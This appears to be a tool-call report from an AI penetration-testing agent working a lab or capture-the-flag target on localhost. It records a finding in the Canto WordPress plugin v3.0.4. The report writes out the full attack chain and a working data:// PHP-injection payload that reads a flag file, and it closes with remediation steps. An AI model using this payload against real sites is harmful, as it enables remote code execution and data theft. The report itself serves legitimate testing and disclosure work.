# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Task**: 1-4
- **Identifier**: report_canto_lfi_rce
- **Call ID**: 3KdDxA62eyFadyYePhtwEmwyLI1

## Parameters

Parameter generation took **14.77s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "cybersecurity-risk",
  "identifier": "report_canto_lfi_rce",
  "params": {
    "target": "http://127.0.0.1:32818/wp-content/plugins/canto/includes/lib/download.php",
    "title": "Canto 插件 v3.0.4 wp_abspath 参数未过滤导致 PHP Stream Wrapper 文件读取 / Canto Plugin LFI via data:// Wrapper",
    "type": "path-traversal",
    "severity": "high",
    "summary": "Canto WordPress 插件 v3.0.4 的 includes/lib/download.php 文件可直接通过 HTTP 访问，且缺少 if (!defined('ABSPATH')) exit 保护。文件将用户可控的 $_REQUEST['wp_abspath'] 参数未经任何过滤直接拼入 require_once() 调用，攻击者可通过 PHP data:// stream wrapper 注入任意 PHP 代码实现文件读取。实测通过 wp_abspath=data://text/plain,<?php readfile('/FLAG.txt'); ?># 成功读取服务器根目录 /FLAG.txt，返回 flag{24796716-6e4f-4db6-adcb-2bc42d4c0fb3}。同类漏洞存在于 get.php、detail.php、tree.php、sizes.php、copy-media.php 等文件。",
    "parameter": "wp_abspath",
    "payload": "data://text/plain,<?php readfile('/FLAG.txt'); ?>#",
    "request-file": "/home/djx/yakit-projects/temp/http-request-2122869201.txt",
    "response-file": "/home/djx/yakit-projects/temp/http-response-2083324823.txt"
  }
}
```

<|TOOL_PARAM_evidence_f83KT|>
攻击链：
1. 指纹确认 WordPress 7.1.3 + Rock Tune 主题，扫描发现 wp-content/plugins/canto/ 目录返回 200
2. 从 /wp-content/uploads/2024/06/ 下载 canto.3.0.4.zip 并解压审计源码
3. download.php 首行：require_once($_REQUEST['wp_abspath'] . '/wp-admin/admin.php')，wp_abspath 无 sanitize_text_field
4. 文件无 ABSPATH 保护，可直接 HTTP 访问；wp_abspath=/var/www/html 时 WordPress 加载但 admin.php 返回 302 要求认证
5. 绕过认证：利用 PHP data:// stream wrapper，拼接后完整路径为 require_once("data://text/plain,<?php readfile('/FLAG.txt'); ?>#/wp-admin/admin.php")
6. PHP 执行 data:// 内容中的 PHP 代码，# 将后续 /wp-admin/admin.php 变为注释，跳过 WordPress 加载和认证检查
7. 响应 HTTP 500 但 body 包含 flag{24796716-6e4f-4db6-adcb-2bc42d4c0fb3}#/wp-admin/admin.php，证明 readfile 成功执行

同类受影响文件：get.php, detail.php, tree.php, sizes.php (使用 $_REQUEST["abspath"] + urldecode), copy-media.php (使用 $_POST["abspath"] + urldecode)
<|TOOL_PARAM_evidence_END_f83KT|>

<|TOOL_PARAM_solution_f83KT|>
1. 在所有 canto/includes/lib/*.php 文件头部添加 if (!defined('ABSPATH')) exit; 防止直接访问
2. 对 wp_abspath / abspath 参数使用 sanitize_text_field() 或白名单验证，禁止 PHP stream wrapper 协议
3. 在 php.ini 中设置 allow_url_include=Off 禁止 data:// 和 php:// 包装器在 include/require 中使用
4. 升级 Canto 插件至最新安全版本或彻底移除该插件
5. 配置 Nginx/Apache .htaccess 或 location 规则禁止直接访问 wp-content/plugins/*/includes/lib/ 路径
<|TOOL_PARAM_solution_END_f83KT|>
``````````

### Parsed Parameters (YAML)

``````````yaml
evidence: |-
    攻击链：
    1. 指纹确认 WordPress 7.1.3 + Rock Tune 主题，扫描发现 wp-content/plugins/canto/ 目录返回 200
    2. 从 /wp-content/uploads/2024/06/ 下载 canto.3.0.4.zip 并解压审计源码
    3. download.php 首行：require_once($_REQUEST['wp_abspath'] . '/wp-admin/admin.php')，wp_abspath 无 sanitize_text_field
    4. 文件无 ABSPATH 保护，可直接 HTTP 访问；wp_abspath=/var/www/html 时 WordPress 加载但 admin.php 返回 302 要求认证
    5. 绕过认证：利用 PHP data:// stream wrapper，拼接后完整路径为 require_once("data://text/plain,<?php readfile('/FLAG.txt'); ?>#/wp-admin/admin.php")
    6. PHP 执行 data:// 内容中的 PHP 代码，# 将后续 /wp-admin/admin.php 变为注释，跳过 WordPress 加载和认证检查
    7. 响应 HTTP 500 但 body 包含 flag{24796716-6e4f-4db6-adcb-2bc42d4c0fb3}#/wp-admin/admin.php，证明 readfile 成功执行

    同类受影响文件：get.php, detail.php, tree.php, sizes.php (使用 $_REQUEST["abspath"] + urldecode), copy-media.php (使用 $_POST["abspath"] + urldecode)
parameter: wp_abspath
payload: data://text/plain,<?php readfile('/FLAG.txt'); ?>#
request-file: /home/djx/yakit-projects/temp/http-request-2122869201.txt
response-file: /home/djx/yakit-projects/temp/http-response-2083324823.txt
severity: high
solution: |-
    1. 在所有 canto/includes/lib/*.php 文件头部添加 if (!defined('ABSPATH')) exit; 防止直接访问
    2. 对 wp_abspath / abspath 参数使用 sanitize_text_field() 或白名单验证，禁止 PHP stream wrapper 协议
    3. 在 php.ini 中设置 allow_url_include=Off 禁止 data:// 和 php:// 包装器在 include/require 中使用
    4. 升级 Canto 插件至最新安全版本或彻底移除该插件
    5. 配置 Nginx/Apache .htaccess 或 location 规则禁止直接访问 wp-content/plugins/*/includes/lib/ 路径
summary: Canto WordPress 插件 v3.0.4 的 includes/lib/download.php 文件可直接通过 HTTP 访问，且缺少 if (!defined('ABSPATH')) exit 保护。文件将用户可控的 $_REQUEST['wp_abspath'] 参数未经任何过滤直接拼入 require_once() 调用，攻击者可通过 PHP data:// stream wrapper 注入任意 PHP 代码实现文件读取。实测通过 wp_abspath=data://text/plain,<?php readfile('/FLAG.txt'); ?># 成功读取服务器根目录 /FLAG.txt，返回 flag{24796716-6e4f-4db6-adcb-2bc42d4c0fb3}。同类漏洞存在于 get.php、detail.php、tree.php、sizes.php、copy-media.php 等文件。
target: http://127.0.0.1:32818/wp-content/plugins/canto/includes/lib/download.php
title: Canto 插件 v3.0.4 wp_abspath 参数未过滤导致 PHP Stream Wrapper 文件读取 / Canto Plugin LFI via data:// Wrapper
type: path-traversal
``````````

## Execution Result

(empty)

## STDOUT

``````````
[risk][HIGH] Canto Plugin LFI via data:// Wrapper | URL: http://127.0.0.1:32818/wp-content/plugins/canto/includes/lib/download.php | Type: path-traversal
``````````

## STDERR

(empty)
